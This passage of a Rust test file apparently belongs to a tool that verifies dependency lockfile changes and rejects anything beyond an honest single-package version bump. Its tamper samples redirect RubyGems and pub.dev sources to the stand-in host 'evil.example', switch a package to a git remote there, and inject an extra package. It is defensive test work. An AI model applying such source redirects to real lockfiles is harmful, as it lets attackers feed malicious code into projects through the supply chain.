            &gems("1.0.1"),
            "p",
            "1.0.1",
            &[
                ("https://rubygems.org/", "https://evil.example/"),
                ("GEM\n", "GIT\n  remote: https://evil.example/p\n  specs:\n\nGEM\n"),
                ("  p\n", "  p\n  q\n"),
                ("2.5.0", "2.0.0"),
            ],
        );
        let dart = |v: &str| {
            format!(
                "packages:\n  p:\n    dependency: \"direct main\"\n    description:\n      name: p\n      sha256: \"{HASH}\"\n      url: \"https://pub.dev\"\n    \
source: hosted\n    version: \"{v}\"\nsdks:\n  dart: \">=3.0.0 <4.0.0\"\n"
            )
        };
        only_honest(
            "pubspec.lock",
            &dart("1.0.0"),
            &dart("1.0.1"),
            "p",
            "1.0.1",
            &[("https://pub.dev", "https://evil.example"), ("source: hosted", "source: git"), ("name: p\n", "name: q\n")],
        );
    }

    #[test]
    fn what_cannot_be_checked_is_refused() {
        let old = [];
        for (path, before, after) in [
            ("composer.lock", r#"{"packages":[]}"#, r#"{"packages":[],"packages-dev":[]}"#),
            ("composer.json", "{}", r#"{"require":{"a/b":"^1"}}"#),
            ("Gemfile", "", "x"),
            ("pnpm-lock.yaml", "lockfileVersion: '9.0'\n", "lockfileVersion: '9.0'\nx: &a 1\n"),
            ("package-lock.json", "{}", "not json"),
        ] {
            let e = format!("{:#}", check(path, before, after, &up("p", "1.0.1", &old)).unwrap_err());
            assert!(e.len() > path.len(), "{e}");
        }
    }
}
